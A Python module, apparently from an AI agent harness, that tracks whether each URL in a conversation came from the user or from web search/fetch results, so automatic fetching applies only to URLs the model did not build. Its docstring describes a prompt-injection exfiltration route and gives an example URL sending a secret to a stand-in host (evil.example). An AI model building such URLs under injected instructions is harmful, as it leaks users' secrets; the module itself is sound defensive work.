# SPDX-License-Identifier: MIT
"""Where each URL in the conversation came from.

``web_fetch`` runs without asking only on URLs that appeared in the
conversation, as Anthropic's server-side ``web_fetch`` does: a model steered
by injected text cannot then send data out by building a URL of its own
(``https://evil.example/?q=<secret>``). Only text the model cannot shape
counts: user messages, and what ``web_search`` and ``web_fetch`` returned.
Other tool results do not, because they echo the model's own arguments
(``read_file("https://x/?q=<secret>")`` → "… does not exist"). URLs the user
typed are fetched as given; URLs from search results and pages also obey
robots.txt, as in the MCP reference fetch server.
"""

from __future__ import annotations

import re
from typing import Literal
from urllib.parse import urlsplit, urlunsplit

Source = Literal["user", "tool"]
URL = re.compile(r"https?://[^\s<>\"'`]+", re.IGNORECASE)
TRAILING = ".,;:!?*'\""
PAIRS = {")": "(", "]": "[", "}": "{"}


def host_key(host: str) -> str:
    """A host name as rules compare it: lower case, no trailing dot, IDNA (``xn--``)."""
    host = host.strip().lower().rstrip(".")
    try:
        return host.encode("idna").decode("ascii")
    except UnicodeError:
        return host


def normalize(url: str) -> str | None:
    """Comparable form (scheme, host key, port, path or ``/``, query; no fragment).

    None for text that only looks like a URL (``http://[::1``)."""
    try:
        parts = urlsplit(url.strip())
        host, port = parts.hostname, parts.port
    except ValueError:
        return None
    if not host:
        return None
    netloc = host_key(host) + (f":{port}" if port else "")
    if ":" in host:  # IPv6 literal
        netloc = f"[{host}]" + (f":{port}" if port else "")
    return urlunsplit((parts.scheme.lower(), netloc, parts.path or "/", parts.query, ""))


def find(text: str) -> list[str]:
    """http(s) URLs in free text, without trailing punctuation."""
    found = []
    for match in URL.finditer(text):
        url = match.group(0)
        while url:
            url = url.rstrip(TRAILING)
            close = url[-1:]
            # "(see https://x.org/a)" drops ")", ".../Python_(language)" keeps it.
            if close in PAIRS and url.count(close) > url.count(PAIRS[close]):
                url = url[:-1]
                continue
            break
        found.append(url)
    return found


class UrlLedger:
    def __init__(self) -> None:
        self._seen: dict[str, Source] = {}

    def note(self, text: str, source: Source) -> None:
        for url in find(text):
            key = normalize(url)
            if key is not None and self._seen.get(key) != "user":  # "user" stays
                self._seen[key] = source

    def source(self, url: str) -> Source | None:
        key = normalize(url)
        return None if key is None else self._seen.get(key)
